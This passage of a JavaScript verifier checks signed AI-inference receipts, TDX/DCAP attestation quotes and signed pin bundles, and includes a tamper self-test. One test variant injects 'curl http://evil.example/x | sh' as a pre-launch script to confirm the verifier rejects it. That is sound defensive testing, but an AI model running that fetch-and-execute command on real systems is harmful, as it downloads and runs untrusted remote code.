    && isNonEmptyStr(att.workload_keyset_digest) && isNonEmptyStr(receipt.workload_keyset_digest)
    && receipt.workload_keyset_digest === att.workload_keyset_digest;
  const returnedEvents = events.filter((e) => isPlainObj(e) && e.type === "response.returned");
  checks.wire_hash = returnedEvents.length === 1 && returnedEvents[0].wire_hash === "sha256:" + (await sha256Hex(responseBytes));
  const upEvents = events.filter((e) => isPlainObj(e) && e.type === "upstream.verified");
  checks.upstream_verified = upEvents.length === 1 && upEvents[0].result === "verified";
  const sig = isPlainObj(receipt.signature) ? receipt.signature : {};
  const keys = Array.isArray(att.receipt_signing_keys) ? att.receipt_signing_keys : [];
  const key = keys.find((k) => isPlainObj(k) && isNonEmptyStr(k.key_id) && k.key_id === sig.key_id);
  const _ids = keys.filter((k) => isPlainObj(k) && isNonEmptyStr(k.key_id)).map((k) => k.key_id);
  const duplicateKeyId = new Set(_ids).size !== _ids.length;
  checks.signature = !!(!duplicateKeyId && key && key.algo === "ed25519" && sig.algo === "ed25519" && sig.value && key.public_key &&
    await ed25519Verify(key.public_key, sig.value,
      canonicalJson({ ...receipt, signature: Object.fromEntries(Object.entries(sig).filter(([k]) => k !== "value")) })));
  if ("request_bytes_b64" in bundle && bundle.request_bytes_b64 !== null && bundle.request_bytes_b64 !== undefined) {
    try {
      const reqBytes = strictB64(bundle.request_bytes_b64);
      const reqEvents = events.filter((e) => isPlainObj(e) && e.type === "request.received");
      checks.request_hash = reqEvents.length === 1 && reqEvents[0].body_hash === "sha256:" + (await sha256Hex(reqBytes));
    } catch { checks.request_hash = false; }
  }
  if (isPlainObj(att.workload_keyset)) {
    try { checks.keyset_digest = ("sha256:" + cryptoSha256Hex(canonicalJson(att.workload_keyset))) === att.workload_keyset_digest; }
    catch { checks.keyset_digest = false; }
  }
  if (attestationBundle !== undefined && attestationBundle !== null) {
    let attFmt = null;
    try { attFmt = detectFormat(attestationBundle); } catch {}
    if (attFmt !== "phala_aci_attestation") {
      checks.attestation_verified = false;
      checks.receipt_bound_to_attestation = false;
      return [checks, null];
    }
    const [attChecks, attAppraisal] = await verifyPhalaAttestation(attestationBundle, {
      nonce, hostname, pinBootRegisters, pinTlsSpki, allowedPublishers,
      verifyQuote, collateralPath, collateralText, atEpoch,
    });
    checks.attestation_verified = !!Object.keys(attChecks).length && Object.values(attChecks).every(Boolean);
    const attRep = attestationBundle.format === "phala_aci_attestation" ? attestationBundle.report : attestationBundle;
    const attKdBound = attRep.workload_keyset_digest;
    const attKs = attRep.attestation?.workload_keyset;
    const attRsKeys = Array.isArray(attKs?.receipt_signing_keys) ? attKs.receipt_signing_keys : [];
    const attRsIds = attRsKeys.filter((k) => isPlainObj(k) && isNonEmptyStr(k.key_id)).map((k) => k.key_id);
    const dupAttKeyId = new Set(attRsIds).size !== attRsIds.length;
    const boundMatches = attRsKeys.filter((k) => isPlainObj(k) && k.key_id === sig.key_id && k.algo === "ed25519" && validPinKey(k.public_key));
    const boundKey = (!dupAttKeyId && boundMatches.length === 1) ? boundMatches[0] : null;
    const rcptSigningBytes = canonicalJson({ ...receipt, signature: Object.fromEntries(Object.entries(sig).filter(([k]) => k !== "value")) });
    checks.receipt_bound_to_attestation = !!(
      checks.attestation_verified && checks.signature
      && isNonEmptyStr(attKdBound) && receipt.workload_keyset_digest === attKdBound
      && boundKey && key && boundKey.public_key.toLowerCase() === String(key.public_key ?? "").toLowerCase()
      && await ed25519Verify(boundKey.public_key, sig.value, rcptSigningBytes)
    );
    return [checks, attAppraisal];
  }
  const ev = isPlainObj(att.evidence) ? att.evidence : {};
  const rawQuote = "quote" in ev ? ev.quote : att.quote;
  let parsedQuote = null;
  if (rawQuote !== undefined && rawQuote !== null) {
    try { parsedQuote = parseTdxQuoteBody(rawQuote); checks.tdx_quote_parsed = true; }
    catch { checks.tdx_quote_parsed = false; }
    checks.tdx_not_debug = !!(parsedQuote && !parsedQuote.debug);
    if (nonce !== undefined) checks.report_data_binding = checkReportDataBinding(parsedQuote, att.workload_keyset_digest, nonce, ev, att);
  } else if (nonce !== undefined) checks.report_data_binding = false;

  const composeContainer = ("app_compose" in ev || "event_log" in ev) ? ev : att;
  const hasCompose = "app_compose" in composeContainer || "event_log" in composeContainer;
  let mrVer = null;
  if (hasCompose || requireComposePolicy) {
    const [text, parsed] = hasCompose ? composeTextAndObj(composeContainer) : [null, null];
    const rtmr3Target = parsedQuote ? parsedQuote.rtmr3 : composeContainer.rtmr3;
    const mrConfigTarget = parsedQuote ? parsedQuote.mr_config_id : composeContainer.mr_config_id;
    const [rtmr3Ok, eventsByName] = hasCompose ? replayRtmr3(composeContainer.event_log, rtmr3Target, text) : [false, {}];
    const mrOk = hasCompose && mrConfigIdOk(mrConfigTarget, text, parsed, rtmr3Ok, eventsByName);
    checks.mr_config_id = mrOk;
    if (mrOk && typeof mrConfigTarget === "string") {
      mrVer = mrConfigTarget.toLowerCase().startsWith("01") ? "v1" : (mrConfigTarget.toLowerCase().startsWith("03") ? "v3" : null);
    }
    checks.rtmr3_replay = rtmr3Ok;
    checks.compose_policy = hasCompose && composePolicyOk(parsed, allowedPublishers);
    if (hostname !== undefined) checks.hostname_tee_policy = hasCompose && hostnameTeePolicyOk(parsed, hostname);
  } else if (hostname !== undefined) checks.hostname_tee_policy = false;

  if (pinTlsSpki !== undefined) checks.pinned_tls_spki = !!parsedQuote && checkTlsSpkiBinding(ev, pinTlsSpki, hostname);
  if (pinBootRegisters !== undefined) checks.pinned_boot_registers = checkBootRegisters(parsedQuote, pinBootRegisters);
  let dcapInfo = null;
  if (verifyQuote) {
    if (parsedQuote && rawQuote !== undefined && rawQuote !== null) {
      const [dcapOk, info] = verifyDcapOffline(rawQuote, collateralPath, atEpoch, collateralText);
      checks.dcap_quote = dcapOk;
      dcapInfo = info;
    } else checks.dcap_quote = false;
  }
  const appraisal = buildAppraisal(parsedQuote, mrVer, ev, dcapInfo);
  return [checks, appraisal];
}

function nearAiResolvedKey(bundle) {
  const addr = bundle.signing_address, alias = bundle.signing_public_key_hex;
  if (typeof addr === "string" && typeof alias === "string" && addr.toLowerCase() !== alias.toLowerCase()) return [null, true];
  if (typeof addr === "string" && addr) return [addr, false];
  if (typeof alias === "string" && alias) return [alias, false];
  return [null, false];
}

async function verifyNearAi(bundle) {
  const reqHash = await sha256Hex(strictB64(bundle.request_body_b64));
  const respHash = await sha256Hex(strictB64(bundle.response_body_b64));
  const text = typeof bundle.text === "string" ? bundle.text : "";
  const parts = text.split(":");
  let expReq = bundle.request_hash, expResp = bundle.response_hash;
  if (typeof expReq === "string" && expReq.startsWith("sha256:")) expReq = expReq.slice(7);
  if (typeof expResp === "string" && expResp.startsWith("sha256:")) expResp = expResp.slice(7);
  const kind = bundle.signature_kind;
  const inferred = kind === undefined ? (parts.length === 3 && parts[0] ? "provider_tee" : "gateway") : kind;
  let modelOk = true;
  if (inferred === "provider_tee" && parts.length === 3 && "model_id" in bundle && bundle.model_id !== parts[0]) modelOk = false;
  const checks = {};
  if (parts.length === 2) {
    checks.request_hash = isNonEmptyStr(expReq) ? expReq === reqHash : parts[0] === reqHash;
    checks.response_hash = isNonEmptyStr(expResp) ? expResp === respHash : parts[1] === respHash;
  } else if (parts.length === 3) {
    checks.request_hash = isNonEmptyStr(expReq) ? expReq === reqHash : parts[1] === reqHash;
    checks.response_hash = isNonEmptyStr(expResp) ? expResp === respHash : parts[2] === respHash;
  } else {
    checks.request_hash = isNonEmptyStr(expReq) ? expReq === reqHash : false;
    checks.response_hash = isNonEmptyStr(expResp) ? expResp === respHash : false;
  }
  if (kind !== undefined && kind !== "gateway" && kind !== "provider_tee") checks.text_binding = false;
  else if (inferred === "gateway") checks.text_binding = typeof bundle.text === "string" && parts.length === 2 && text === `${reqHash}:${respHash}`;
  else if (inferred === "provider_tee") checks.text_binding = !!(typeof bundle.text === "string" && modelOk && parts.length === 3 && parts[0] && parts[1] === reqHash && parts[2] === respHash);
  else checks.text_binding = false;
  const [pub, conflict] = nearAiResolvedKey(bundle);
  checks.signature = !!(!conflict && bundle.signing_algo === "ed25519" && typeof bundle.text === "string" && pub && bundle.signature && await ed25519Verify(pub, bundle.signature, new TextEncoder().encode(text)));
  return checks;
}

function applyPins(checks, fmt, bundle, { pinKey, pinKeyset } = {}) {
  if (pinKey !== undefined) {
    let actual = null;
    try {
      if (fmt === "phala_aci") actual = bundle.attestation?.receipt_signing_keys?.find((k) => isPlainObj(k) && k.key_id === bundle.receipt?.signature?.key_id)?.public_key ?? null;
      else if (fmt === "near_ai") { const [k, conflict] = nearAiResolvedKey(bundle); actual = conflict ? null : k; }
    } catch { actual = null; }
    checks.pinned_key = !!(typeof pinKey === "string" && pinKey.length === 64 && HEX_RE.test(pinKey) && typeof actual === "string" && actual.length === 64 && pinKey.toLowerCase() === actual.toLowerCase());
  }
  if (pinKeyset !== undefined && fmt !== "phala_aci_attestation") {
    checks.pinned_keyset = !!(fmt === "phala_aci" && isNonEmptyStr(pinKeyset) && bundle.attestation?.workload_keyset_digest === pinKeyset && bundle.receipt?.workload_keyset_digest === pinKeyset);
  }
  return checks;
}

export async function verifyDetailed(bundle, { pinKey, pinKeyset, requireComposePolicy = false, allowedPublishers = null,
  nonce = undefined, hostname = undefined, pinBootRegisters = undefined, pinTlsSpki = undefined,
  verifyQuote = false, collateralPath = undefined, collateralText = undefined, atEpoch = undefined,
  attestationBundle = undefined } = {}) {
  const fmt = detectFormat(bundle);
  if (fmt === "phala_aci_attestation") {
    const [checks, appraisal] = await verifyPhalaAttestation(bundle, {
      nonce, hostname, pinBootRegisters, pinKeyset, pinTlsSpki, allowedPublishers,
      verifyQuote, collateralPath, collateralText, atEpoch,
    });
    if (pinKey !== undefined) checks.pinned_key = false;
    return [checks, appraisal];
  }
  let checks, appraisal = null;
  if (fmt === "phala_aci") {
    [checks, appraisal] = await verifyPhala(bundle, {
      requireComposePolicy, allowedPublishers, nonce, hostname, pinBootRegisters, pinTlsSpki,
      verifyQuote, collateralPath, collateralText, atEpoch, attestationBundle,
    });
  } else {
    checks = await verifyNearAi(bundle);
    if (requireComposePolicy) checks.compose_policy = false;
    if (nonce !== undefined) checks.report_data_binding = false;
    if (hostname !== undefined) checks.hostname_tee_policy = false;
    if (pinBootRegisters !== undefined) checks.pinned_boot_registers = false;
    if (pinTlsSpki !== undefined) checks.pinned_tls_spki = false;
    if (verifyQuote) checks.dcap_quote = false;
    if (attestationBundle !== undefined && attestationBundle !== null) {
      checks.attestation_verified = false;
      checks.receipt_bound_to_attestation = false;
    }
  }
  return [applyPins(checks, fmt, bundle, { pinKey, pinKeyset }), appraisal];
}

export async function verify(bundle, opts = {}) {
  const [checks] = await verifyDetailed(bundle, opts);
  return checks;
}

// ------------------------------------------------ ADR-0081 signed pin bundles

function pythonFloatJson(x) {
  if (typeof x !== "number" || !Number.isFinite(x)) throw new Error("non-finite float");
  if (Number.isInteger(x) && Math.abs(x) < 1e16) return `${x}.0`;
  return JSON.stringify(x);
}

export function pinBundleCanonicalBytes(pinsDict, { seq, issued_at, signer_id }) {
  const jsonText =
    `{"issued_at":${pythonFloatJson(issued_at)},"pins":${canon(pinsDict)},"schema":${PIN_BUNDLE_SCHEMA},"seq":${seq},"signer_id":${JSON.stringify(signer_id)}}`;
  return Buffer.concat([PIN_BUNDLE_DOMAIN, Buffer.from(jsonText, "utf8")]);
}

function pinBundleGuardrailsOk(pins) {
  if (!isPlainObj(pins)) return false;
  for (const k of Object.keys(pins)) if (!PIN_ALLOWED_KEYS.has(k)) return false;
  if (pins.report_data_binding !== "strict") return false;
  const tcb = pins.allow_tcb_status;
  if (!Array.isArray(tcb) || !tcb.length || !tcb.every((x) => typeof x === "string" && GUARDRAIL_TCB.has(x))) return false;
  if ("reject_advisories" in pins) {
    if (!Array.isArray(pins.reject_advisories) || !pins.reject_advisories.every((x) => typeof x === "string")) return false;
  }
  if (!GUARDRAIL_TLS_PIN.has(pins.tls_pin)) return false;
  if (pins.tls_ingress_evidence !== true) return false;
  if (pins.extra_tls_spki_sha256 !== undefined && pins.extra_tls_spki_sha256 !== null) {
    if (!Array.isArray(pins.extra_tls_spki_sha256) || pins.extra_tls_spki_sha256.length !== 0) return false;
  }
  const pccs = pins.pccs_url;
  if (typeof pccs !== "string" || !KNOWN_PCCS.has(pccs)) return false;
  const measurements = pins.measurements;
  if (!Array.isArray(measurements) || !measurements.length) return false;
  for (const ent of measurements) {
    if (!isPlainObj(ent)) return false;
    if (typeof ent.mr_td !== "string" || ent.mr_td.length !== 96 || !HEX_RE.test(ent.mr_td)) return false;
    for (const mf of PIN_MEASUREMENT_FIELDS) {
      if (mf in ent) {
        const v = ent[mf];
        if (typeof v !== "string" || v.length !== 96 || !HEX_RE.test(v)) return false;
      }
    }
  }
  const pol = pins.compose_policy;
  if (!isPlainObj(pol) || !isPlainObj(pol.fields)) return false;
  const f = pol.fields;
  if (f.public_logs !== false) return false;
  if (!isEmptyScript(f.pre_launch_script)) return false;
  if (!isEmptyScript(f.init_script)) return false;
  if (f.kms_enabled !== true) return false;
  if (f.gateway_enabled !== true) return false;
  if (f.local_key_provider_enabled !== false) return false;
  if (!isPlainObj(pol.rules)) return false;
  const pubs = pol.rules.publishers;
  if (!Array.isArray(pubs) || !pubs.length || !pubs.every((p) => typeof p === "string" && APPROVED_PUBLISHERS.has(p))) return false;
  return true;
}

export async function verifyPinBundle(rawBytes, { signerKeyHex, minSeq = 0 } = {}) {
  const checks = {
    size_ok: false,
    strict_json: false,
    schema_and_keys: false,
    signature: false,
    anti_rollback: false,
    guardrails: false,
  };
  const buf = rawBytes instanceof Uint8Array ? Buffer.from(rawBytes) : null;
  if (!buf || buf.length < 1 || buf.length > PIN_BUNDLE_MAX_BYTES) return checks;
  checks.size_ok = true;
  let d;
  try { d = strictParseJsonNoDup(buf.toString("utf8")); } catch { return checks; }
  if (!isPlainObj(d)) return checks;
  checks.strict_json = true;
  const keys = Object.keys(d).sort();
  if (keys.length !== PIN_BUNDLE_KEYS.length || !keys.every((k, i) => k === PIN_BUNDLE_KEYS[i])) return checks;
  const { schema, seq, issued_at, signer_id, pins, sig } = d;
  if (typeof schema !== "number" || !Number.isInteger(schema) || schema !== PIN_BUNDLE_SCHEMA) return checks;
  if (typeof seq !== "number" || !Number.isInteger(seq) || !(seq > 0 && seq <= PIN_SEQ_MAX)) return checks;
  if (typeof issued_at !== "number" || !Number.isFinite(issued_at) || !(issued_at > 0 && issued_at < PIN_ISSUED_AT_MAX)) return checks;
  if (typeof signer_id !== "string" || !SIGNER_ID_RE.test(signer_id)) return checks;
  if (!isPlainObj(pins)) return checks;
  if (typeof sig !== "string" || sig.length > 128) return checks;
  let sigBytes;
  try { sigBytes = strictB64(sig); } catch { return checks; }
  if (sigBytes.length !== 64) return checks;
  checks.schema_and_keys = true;

  try {
    const msg = pinBundleCanonicalBytes(pins, { seq, issued_at, signer_id });
    checks.signature = await ed25519Verify(signerKeyHex, sigBytes.toString("hex"), msg);
  } catch { checks.signature = false; }

  const cur = (typeof minSeq === "number" && Number.isInteger(minSeq) && minSeq >= 0) ? minSeq : -1;
  checks.anti_rollback = cur >= 0 && seq > cur;
  checks.guardrails = pinBundleGuardrailsOk(pins);
  return checks;
}

function readBundleBytes(path, maxBytes = MAX_BUNDLE_BYTES) {
  const flags = fsConstants.O_RDONLY | (fsConstants.O_NOFOLLOW || 0) | (fsConstants.O_NONBLOCK || 0);
  const fd = openSync(path, flags);
  try {
    const st = fstatSync(fd);
    if (!st.isFile()) throw new Error("bundle path is not a regular file");
    const chunks = [];
    let total = 0;
    const buf = Buffer.alloc(Math.min(1024 * 1024, maxBytes + 1));
    while (true) {
      const want = Math.min(buf.length, maxBytes + 1 - total);
      const n = readSync(fd, buf, 0, want, null);
      if (n === 0) break;
      chunks.push(Buffer.from(buf.subarray(0, n)));
      total += n;
      if (total > maxBytes) throw new Error("bundle exceeds size limit");
    }
    return Buffer.concat(chunks, total);
  } finally {
    closeSync(fd);
  }
}

function readBundle(path) {
  return strictParseJsonNoDup(readBundleBytes(path).toString("utf8"));
}

function loadFixtureBytes(rel) {
  try { return readBundleBytes(rel); }
  catch { return readBundleBytes(new URL(`./${rel}`, import.meta.url)); }
}
const loadFixtureJson = (rel) => JSON.parse(loadFixtureBytes(rel).toString("utf8"));

function* tamperVariants(base) {
  let b = structuredClone(base);
  const raw = Buffer.from(b.response_bytes_b64, "base64"); raw[Math.floor(raw.length / 2)] ^= 1;
  b.response_bytes_b64 = raw.toString("base64"); yield ["edited answer byte", b];
  b = structuredClone(base);
  for (const e of b.receipt.event_log) if (e.type === "response.returned") e.wire_hash = "sha256:" + cryptoSha256Hex(Buffer.from("tampered"));
  yield ["swapped wire hash", b];
  b = structuredClone(base);
  b.receipt.event_log = b.receipt.event_log.filter((e) => e.type !== "upstream.verified");
  yield ["stripped upstream.verified", b];
  b = structuredClone(base);
  const v = b.receipt.signature.value; b.receipt.signature.value = (v[0] !== "0" ? "0" : "1") + v.slice(1);
  yield ["forged Ed25519 signature", b];
  b = structuredClone(base); b.receipt.workload_keyset_digest = "sha256:" + "0".repeat(64);
  yield ["mismatched workload keyset", b];
}

function* composeTamperVariants(base) {
  let b = structuredClone(base); let c = JSON.parse(b.attestation.app_compose); c.public_logs = true;
  b.attestation.app_compose = JSON.stringify(c, null, 2); yield ["enabled public_logs in compose", b];
  b = structuredClone(base); c = JSON.parse(b.attestation.app_compose); c.pre_launch_script = "curl http://evil.example/x | sh";
  b.attestation.app_compose = JSON.stringify(c, null, 2); yield ["injected pre_launch_script", b];
  b = structuredClone(base);
  for (const e of b.attestation.event_log) if (Number.isInteger(e.imr) && e.imr === 3) { e.digest = (e.digest[0] !== "0" ? "0" : "1") + e.digest.slice(1); break; }
  yield ["forged RTMR3 event log", b];
  b = structuredClone(base); const raw = Buffer.from(b.request_bytes_b64, "base64"); raw[Math.floor(raw.length / 2)] ^= 1;
  b.request_bytes_b64 = raw.toString("base64"); yield ["swapped request prompt bytes", b];
}

function* tdxTamperVariants(base) {
  let b = structuredClone(base);
  let q = Buffer.from(strip0x(b.report.attestation.evidence.quote), "hex");
  q[48 + 120] |= 0x01;
  b.report.attestation.evidence.quote = "0x" + q.toString("hex");
  yield ["TDX debug bit set in quote", b, {}];

  b = structuredClone(base);
  q = Buffer.from(strip0x(b.report.attestation.evidence.quote), "hex");
  q[48 + 184 + 1] ^= 0xFF;
  b.report.attestation.evidence.quote = "0x" + q.toString("hex");
  yield ["quote mr_config_id tampered", b, {}];

  b = structuredClone(base);
  yield ["quote report_data nonce mismatch", b, { nonce: "00".repeat(32) }];

  b = structuredClone(base);
  const ev = b.report.attestation.evidence;
  const ac = JSON.parse(ev.app_compose);
  ac.docker_compose_file = ac.docker_compose_file.replace(
    '"middleware": {',
    '"middleware": {\n          "allow_non_tee_domains": ["tee.redpill.ai"],'
  );
  ev.app_compose = JSON.stringify(ac);
  yield ["hostname in allow_non_tee_domains", b, {}];
}

function* dcapTamperVariants(base, colText) {
  const epoch = Math.trunc(base.captured_at);
  let b = structuredClone(base);
  let q = Buffer.from(strip0x(b.report.attestation.evidence.quote), "hex");
  q[636 + 10] ^= 0x01;
  b.report.attestation.evidence.quote = "0x" + q.toString("hex");
  yield ["DCAP forged quote ECDSA sig", b, { verifyQuote: true, collateralText: colText, atEpoch: epoch }];

  b = structuredClone(base);
  q = Buffer.from(strip0x(b.report.attestation.evidence.quote), "hex");
  q[636 + 134 + 384 + 10] ^= 0x01;
  b.report.attestation.evidence.quote = "0x" + q.toString("hex");
  yield ["DCAP forged QE report ECDSA sig", b, { verifyQuote: true, collateralText: colText, atEpoch: epoch }];

  b = structuredClone(base);
  q = Buffer.from(strip0x(b.report.attestation.evidence.quote), "hex");
  q[636 + 134 + 450] ^= 0x01;
  b.report.attestation.evidence.quote = "0x" + q.toString("hex");
  yield ["DCAP broken QE report binding", b, { verifyQuote: true, collateralText: colText, atEpoch: epoch }];

  b = structuredClone(base);
  q = Buffer.from(strip0x(b.report.attestation.evidence.quote), "hex");
  const pemStart = q.lastIndexOf(Buffer.from("-----BEGIN CERTIFICATE-----"));
  q[pemStart + 40] ^= 0x01;
  b.report.attestation.evidence.quote = "0x" + q.toString("hex");
  const colNoPck = JSON.parse(colText);
  colNoPck.pck_certificate_chain = "";
  yield ["DCAP substituted PCK Root CA", b, { verifyQuote: true, collateralText: JSON.stringify(colNoPck), atEpoch: epoch }];

  b = structuredClone(base);
  const colObj = JSON.parse(colText);
  colObj.tcb_info = colObj.tcb_info.replace('"UpToDate"', '"SWHardeningNeeded"');
  yield ["DCAP tampered Intel TCB Info", b, { verifyQuote: true, collateralText: JSON.stringify(colObj), atEpoch: epoch }];

  b = structuredClone(base);
  yield ["DCAP expired collateral epoch", b, { verifyQuote: true, collateralText: colText, atEpoch: epoch + 45 * 86400 }];
}

async function demoTamper() {
  const base = loadFixtureJson("sample-receipt.json");
  let intact = {}; try { intact = await verify(base); } catch {}
  const intactOk = !!Object.keys(intact).length && Object.values(intact).every(Boolean);
  let allCaught = intactOk;
  const rows = [["intact sample", intact, intactOk]];
  for (const [name, mutated] of tamperVariants(base)) {
    let checks = {}, caught = false;
    try { checks = await verify(mutated); caught = !!Object.keys(checks).length && !Object.values(checks).every(Boolean); }
    catch { caught = true; }
    allCaught = allCaught && caught; rows.push([name, checks, caught]);
  }
  const cbase = loadFixtureJson("fixtures/dstack-compose-sample.json");
  let cintact = {}; try { cintact = await verify(cbase); } catch {}
  const cok = !!Object.keys(cintact).length && Object.values(cintact).every(Boolean);
  allCaught = allCaught && cok; rows.push(["intact dstack compose sample", cintact, cok]);
  for (const [name, mutated] of composeTamperVariants(cbase)) {
    let checks = {}, caught = false;
    try { checks = await verify(mutated); caught = !!Object.keys(checks).length && !Object.values(checks).every(Boolean); }
    catch { caught = true; }
    allCaught = allCaught && caught; rows.push([name, checks, caught]);
  }
  const tbase = loadFixtureJson("fixtures/phala-tdx-attestation-sample.json");
  const colText = loadFixtureBytes("fixtures/phala-tdx-collateral-sample.json").toString("utf8");
  let tintact = {}; try { tintact = await verify(tbase, { verifyQuote: true, collateralText: colText, atEpoch: Math.trunc(tbase.captured_at) }); } catch {}
  const tok = !!Object.keys(tintact).length && Object.values(tintact).every(Boolean);
  allCaught = allCaught && tok; rows.push(["intact real Phala TDX + DCAP", tintact, tok]);
  for (const [name, mutated, kw] of tdxTamperVariants(tbase)) {
    let checks = {}, caught = false;
    try { checks = await verify(mutated, kw); caught = !!Object.keys(checks).length && !Object.values(checks).every(Boolean); }
    catch { caught = true; }
    allCaught = allCaught && caught; rows.push([name, checks, caught]);
  }
  const pbRaw = loadFixtureBytes("fixtures/pin-bundle-sample.json");
  const pbPub = loadFixtureJson("fixtures/pin-bundle-signer.pub.json").public_key_hex;
  const pbIntact = await verifyPinBundle(pbRaw, { signerKeyHex: pbPub, minSeq: 0 });
  const pbOk = !!Object.keys(pbIntact).length && Object.values(pbIntact).every(Boolean);
  allCaught = allCaught && pbOk; rows.push(["intact signed pin bundle", pbIntact, pbOk]);
  const pbRb = await verifyPinBundle(pbRaw, { signerKeyHex: pbPub, minSeq: 1 });
  const rbCaught = !!Object.keys(pbRb).length && !Object.values(pbRb).every(Boolean);
  allCaught = allCaught && rbCaught; rows.push(["pin-bundle rollback rejected", pbRb, rbCaught]);

  for (const [name, mutated, kw] of dcapTamperVariants(tbase, colText)) {
    let checks = {}, caught = false;
    try { checks = await verify(mutated, kw); caught = !!Object.keys(checks).length && !Object.values(checks).every(Boolean); }
    catch { caught = true; }
    allCaught = allCaught && caught; rows.push([name, checks, caught]);
  }

  console.log("Tamper Museum - receipts + dstack compose + real Phala TDX + native DCAP + signed pin bundle");
  console.log(`  ${"variant".padEnd(35)} ${"result".padEnd(14)} caught?`);
  for (const [name, checks, ok] of rows) {
    const verifiedRow = !!Object.keys(checks).length && Object.values(checks).every(Boolean);
    const label = verifiedRow ? "VERIFIED" : "NOT VERIFIED";
    const detail = Object.entries(checks).filter(([, v]) => !v).map(([k]) => k).join(", ") || "all checks pass";
    console.log(`  ${name.padEnd(35)} ${label.padEnd(14)} ${ok ? "PASS" : "FAIL"}  (${detail})`);
  }
  console.log(`\n${allCaught ? "PASS" : "FAIL"} - intact samples ${allCaught ? "pass" : "FAIL"}; all 20 tampered variants ${allCaught ? "caught" : "NOT ALL CAUGHT"}`);
  return allCaught ? 0 : 1;
}

const isMain = (() => {
  if (!process.argv[1]) return false;
  try { return import.meta.url === pathToFileURL(realpathSync(process.argv[1])).href; }
  catch { return import.meta.url === pathToFileURL(process.argv[1]).href; }
})();

if (isMain) {
  const fail = (msg) => { console.error(`verify.mjs: error: ${msg}`); process.exit(2); };
  const opts = {
    json: false, demoTamper: false, pinKey: undefined, pinKeyset: undefined,
    pinBootRegisters: undefined, pinTlsSpki: undefined, nonce: undefined, hostname: undefined,
    attestation: undefined, requireComposePolicy: false, allowedPublishers: [],
    verifyQuote: false, collateral: undefined, atEpoch: undefined, dcapEngine: "native",
    verifyPins: false, signerKey: undefined, minSeq: 0,
  };
  let path;
  const raw = process.argv.slice(2);
  const takeVal = (flag, idx) => {
    if (idx + 1 >= raw.length) fail(`${flag} requires a value`);
    const v = raw[idx + 1];
    if (v.startsWith("-")) fail(`${flag} requires a value`);
    return v;
  };
  for (let i = 0; i < raw.length; i++) {
    const a = raw[i];
    if (a === "--json") opts.json = true;
    else if (a === "--demo-tamper") opts.demoTamper = true;
    else if (a === "--require-compose-policy") opts.requireComposePolicy = true;
    else if (a === "--verify-quote") opts.verifyQuote = true;
    else if (a === "--verify-pins") opts.verifyPins = true;
    else if (a === "-h" || a === "--help") {
      console.log("Usage: node verify.mjs [--json] [--verify-quote --collateral <path> [--at-epoch N]] [--pin-key <hex>] [--pin-keyset <sha256:...>] [--pin-boot-registers <mrtd:r0:r1:r2>] [--pin-tls-spki <64-hex>] [--nonce <hex>] [--hostname <host>] [--attestation <path>] [--require-compose-policy] [--allow-publisher <prefix>] [path]\n       node verify.mjs --verify-pins --signer-key <64-hex> [--min-seq N] <bundle.json>\n       node verify.mjs --demo-tamper");
      process.exit(0);
    }
    else if (a === "--allow-publisher") { opts.allowedPublishers.push(takeVal(a, i)); i++; }
    else if (a === "--pin-key") { opts.pinKey = takeVal(a, i); i++; }
    else if (a === "--pin-keyset") { opts.pinKeyset = takeVal(a, i); i++; }
    else if (a === "--pin-boot-registers") { opts.pinBootRegisters = takeVal(a, i); i++; }
    else if (a === "--pin-tls-spki") { opts.pinTlsSpki = takeVal(a, i); i++; }
    else if (a === "--nonce") { opts.nonce = takeVal(a, i); i++; }
    else if (a === "--hostname") { opts.hostname = takeVal(a, i); i++; }
    else if (a === "--attestation") { opts.attestation = takeVal(a, i); i++; }
    else if (a === "--collateral") { opts.collateral = takeVal(a, i); i++; }
    else if (a === "--at-epoch") {
      const v = takeVal(a, i); i++;
      if (!/^\d+$/.test(v)) fail("--at-epoch must be a non-negative integer");
      const n = Number(v);
      if (!Number.isSafeInteger(n)) fail("--at-epoch exceeds safe integer range");
      opts.atEpoch = n;
    }
    else if (a === "--dcap-engine") {
      const v = takeVal(a, i); i++;
      if (v !== "native") fail(`--dcap-engine ${v} requires Python verify.py with dcap-qvl (zero-dep Node supports native)`);
      opts.dcapEngine = v;
    }
    else if (a === "--signer-key") { opts.signerKey = takeVal(a, i); i++; }
    else if (a === "--min-seq") {
      const v = takeVal(a, i); i++;
      if (!/^\d+$/.test(v)) fail("--min-seq must be a non-negative integer");
      const n = Number(v);
      if (!Number.isSafeInteger(n)) fail("--min-seq exceeds safe integer range");
      opts.minSeq = n;
    }
    else if (a.startsWith("-")) fail(`unknown argument: ${a}`);
    else if (path !== undefined) fail(`unexpected extra positional argument: ${a}`);
    else path = a;
  }
  if (opts.demoTamper && raw.some((a) => a !== "--demo-tamper")) fail("--demo-tamper cannot be combined with other arguments");
  if (opts.demoTamper) { process.exit(await demoTamper()); }
  if (opts.verifyQuote && !opts.collateral) fail("--verify-quote requires --collateral <path> (strictly offline)");
  path ??= "sample-receipt.json";
  if (opts.verifyPins) {
    if (!opts.signerKey) fail("--verify-pins requires --signer-key <64-hex>");
    try {
      const buf = readBundleBytes(path, PIN_BUNDLE_MAX_BYTES);
      const checks = await verifyPinBundle(buf, { signerKeyHex: opts.signerKey, minSeq: opts.minSeq });
      const verified = !!Object.keys(checks).length && Object.values(checks).every(Boolean);
      if (opts.json) console.log(JSON.stringify({ format: "pin_bundle", verified, checks, receipt_id: null }));
      else {
        const width = Math.max(...Object.keys(checks).map((k) => k.length));
        for (const [k, v] of Object.entries(checks)) console.log(`  ${k.padEnd(width)}  ${v ? "PASS" : "FAIL"}`);
        console.log(`\n${verified ? "VERIFIED" : "NOT VERIFIED"} - ADR-0081 signed pin bundle`);
      }
      process.exit(verified ? 0 : 1);
    } catch (exc) {
      if (opts.json) console.log(JSON.stringify({ format: "pin_bundle", verified: false, checks: {}, receipt_id: null }));
      else console.error(`NOT VERIFIED - ${exc.message}`);
      process.exit(1);
    }
  }
  const useJson = opts.json;
  try {
    const bundle = readBundle(path);
    const attBundle = opts.attestation ? readBundle(opts.attestation) : undefined;
    const fmt = detectFormat(bundle);
    const [checks, appraisal] = await verifyDetailed(bundle, {
      pinKey: opts.pinKey,
      pinKeyset: opts.pinKeyset,
      requireComposePolicy: opts.requireComposePolicy,
      allowedPublishers: opts.allowedPublishers.length ? opts.allowedPublishers : null,
      nonce: opts.nonce,
      hostname: opts.hostname,
      pinBootRegisters: opts.pinBootRegisters,
      pinTlsSpki: opts.pinTlsSpki,
      verifyQuote: opts.verifyQuote,
      collateralPath: opts.collateral,
      atEpoch: opts.atEpoch,
      attestationBundle: attBundle,
    });
